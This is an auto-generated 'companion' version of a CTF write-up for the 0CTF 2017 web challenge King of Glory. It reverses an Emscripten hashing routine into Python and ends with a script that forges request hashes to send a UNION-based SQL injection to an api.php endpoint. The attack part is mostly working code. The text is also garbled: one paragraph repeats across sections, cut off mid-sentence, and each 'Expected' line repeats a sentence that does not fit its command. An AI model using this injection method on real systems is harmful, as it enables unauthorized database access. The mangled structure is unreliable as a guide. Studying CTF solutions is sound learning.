# King of Glory

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-869695DF7C0A0BC0`
> Repository: pwning/public-writeup
> Original path: 0ctf2017/KoG/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/0ctf2017/KoG/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 0 CTF 2017
**Difficulty:** 

## Description

In this web problem, we encounter a page with no obvious content (save a title). Upon further examination, we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp. Given the only other included JavaScript is in the file functionn.js, it is reasonable to assume that this is where the hashing function lies. Once we examine functionn.js, we immediately see that it is a compiled EMSCRIPTEN file, which means that it was originally native code that had been compiled to js via llvm. Fortunately for us, a quick examination of the code yields that the first of the EMSCRIPTEN-compiled functions is ZN5HASH14initEv. This is a clear example of c++

## Concept

In this web problem, we encounter a page with no obvious content (save a title). Upon further examination, we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp. Given the only other included JavaScript is in the file functionn.js, it is reasonable to assume that this is where the hashing function lies. Once we examine functionn.js, we immediately see that it is a compiled EMSCRIPTEN file, which means that it was originally native code that had been compiled to js via llvm. Fortunately for us, a quick examination of the code yields that the first of the EMSCRIPTEN-compiled functions is ZN5HASH14initEv. This is a clear example of c++

## Objective

Reproduce the documented solution for King of Glory and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- A Bit of Reversing
- A Bit of Reversing (command 2)
- A Bit of Reversing (command 3)
- Transition to Web

## Tools

python, file

## Phases

### analysis: A Bit of Reversing

In this web problem, we encounter a page with no obvious content (save a title). Upon further examination, we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp. Given the only other included JavaScript is in the file functionn.js, it is reasonable to assume that this is where the hashing function lies. Once we examine functionn.js, we immediately see that it is a compiled EMSCRIPTEN file, which means that it was originally native code

```js
printString = function(idx) {
	var zout = ""
	for (var i = idx; HEAP8[i] != 0; i++) {
		 zout += String.fromCharCode(HEAP8[i])
	}
	console.log(zout)
}
```

**Expected:** we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp.

### analysis: A Bit of Reversing (command 2)

In this web problem, we encounter a page with no obvious content (save a title). Upon further examination, we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp. Given the only other included JavaScript is in the file functionn.js, it is reasonable to assume that this is where the hashing function lies. Once we examine functionn.js, we immediately see that it is a compiled EMSCRIPTEN file, which means that it was originally native code

```js
printBString = function(idx) {
	printString(HEAP32[idx+8>>2])
}
```

**Expected:** we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp.

### analysis: A Bit of Reversing (command 3)

In this web problem, we encounter a page with no obvious content (save a title). Upon further examination, we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp. Given the only other included JavaScript is in the file functionn.js, it is reasonable to assume that this is where the hashing function lies. Once we examine functionn.js, we immediately see that it is a compiled EMSCRIPTEN file, which means that it was originally native code

```python
import hashlib

def md5 (string):
    m = hashlib.md5()
    m.update(string)
    return m.hexdigest()

def run (val, time):
    intermed = md5("Start_here_")[6:16+6]
    string = intermed+val+" This_is_salt"+str(time)
    hash = md5(string)
    return hash+"|"+str(time)+"|yo"
```

**Expected:** we see that the page is looking for an id parameter and then calling a function on it to get a hash and timestamp.

### analysis: Transition to Web

Now that we have the hashing algorithm, we can look at what it does once it generates the hash. It sends it to /api.php and passes in the original value and the hash and time. We notice that it throws an error if you provide an improper hash, but if you provide a proper hash and value less than 6, it will generate a name. Otherwise, if you hash and send a string, it generates a 500 error. From here, its not much a logical leap that the rest of the problem would be SQL injection. In fact, the inj

```python
import hashlib
import requests

def md5 (string):
    m = hashlib.md5()
    m.update(string)
    return m.hexdigest()

def run(val, time):
    intermed = md5("Start_here_")[6:16+6]
    string = intermed+val+" This_is_salt"+str(time)
    hash = md5(string)
    payload = {'id':val, 'hash':hash, 'time':time}
    return requests.get('http://{target_ip}:11181/api.php',params=payload)

r = run("123 UNION ALL SELECT 0,hey FROM fl4g", "1489810337")
print(r.text)
```

## Source

- Repository: `pwning/public-writeup`
- Path: `0ctf2017/KoG/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/0ctf2017/KoG/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
